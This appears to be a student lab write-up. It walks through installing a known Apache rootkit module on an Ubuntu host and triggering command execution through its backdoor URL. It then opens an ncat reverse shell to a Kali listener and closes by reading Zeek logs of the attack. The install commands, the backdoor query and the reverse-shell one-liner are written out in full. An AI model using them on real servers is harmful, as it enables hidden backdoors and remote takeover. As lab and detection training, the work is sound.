# Installing Apache RootKit on Ubuntu: 

On my Xubuntu machine in the terminal emulator I need to run the following commands:

```
sudo apt update

sudo apt install apache2 apache2-dev apache2-utils ncat

cd /tmp

wget -c https://github.com/vxunderground/MalwareSourceCode/blob/main/Linux/Rootkits/Rootkit.Linux.Apache-rootkit.7z

7z e Rootkit.Linux.Apache-rootkit.7z

sudo apxs -c -i mod_authg.c
```

Output from `sudo apt install apache2 apache2-dev apache2-utils ncat`:

![image](https://github.com/user-attachments/assets/a0685259-c830-4ce1-aa31-cd4819b902f5)

Contents of `/tmp` after installation:

![image](https://github.com/user-attachments/assets/28ea7806-aa4a-472b-a3d2-142271c178a8)

Output after running `wget -c https://github.com/vxunderground/MalwareSourceCode/blob/main/Linux/Rootkits/Rootkit.Linux.Apache-rootkit.7z`:

![image](https://github.com/user-attachments/assets/5c463e08-a10f-4e8b-b713-1b27f4391e3a)

Output after 7z e Rootkit.Linux.Apache-rootkit.7z:

![image](https://github.com/user-attachments/assets/5dc72812-e6e3-4a53-9e1f-e2dc44fadf35)

Output after running `sudo apxs -c -i mod_authg.c`:

![image](https://github.com/user-attachments/assets/274bb61a-fc2d-4b82-af10-d44027914b4b)

Added the following to the end of the apache2.conf file:

![image](https://github.com/user-attachments/assets/c4b4a0b9-d474-4d48-9e48-0f82cba1db56)

Now restart apache and run the command `lynx -mime_header http://localhost/authg?c=id`

NOTE: You may need to install Lynx with `sudo apt install lynx`

Deliverable 1:

![image](https://github.com/user-attachments/assets/322bb2e7-3886-4de7-9a77-8e797fc6229a)

Now on the kali box we can test that everything worked with the command in this screenshot:

![image](https://github.com/user-attachments/assets/b793d963-0628-412c-b841-744f2a4cf814)

***
# Shell access w/ Apache backdoor:

On the kali box we need to run the following:

```
nc -vnlp 5555

http://ubuntu-ip-address/authg?c='/bin/sh|%20ncat%20kali-ip-address%205555%20-e%20/bin/bash
```

Initial output:

![image](https://github.com/user-attachments/assets/b8cbaa8c-0504-4a11-9afa-ab6341d67a8f)


You can see in that image that the listener has connected to the webpage 

Deliverable 2:

![image](https://github.com/user-attachments/assets/0a242249-75cf-4ae8-aafa-282fb176ab68)

***
# Time for Zeek

Deliverable 3:

![image](https://github.com/user-attachments/assets/1f21e1e9-e6b2-468f-98ee-a4b2a5c9ac19)

![image](https://github.com/user-attachments/assets/d90b272c-e0a9-4346-afdc-38731e91e1d5)

The first screenshot suggests the activity might involve command injection or malicious use of HTTP to compromise a server because of the following we can tell:

Source (id.orig_h & id.orig_p): 192.168.1.10:43250 is the client that initiated the request.

Destination (id.resp_h & id.resp_p): 192.168.1.20:80 is the server that responded.

HTTP Method (method): GET is used to request a resource.

URI: /authg?c=/bin/sh|ncat indicates a potential exploit attempt to execute a shell command using ncat.

Status Code (status_code): 200 confirms the server responded successfully

In the second screenshot, the rejected and reset TCP connections suggest scanning or probing behavior, potentially a reconnaissance phase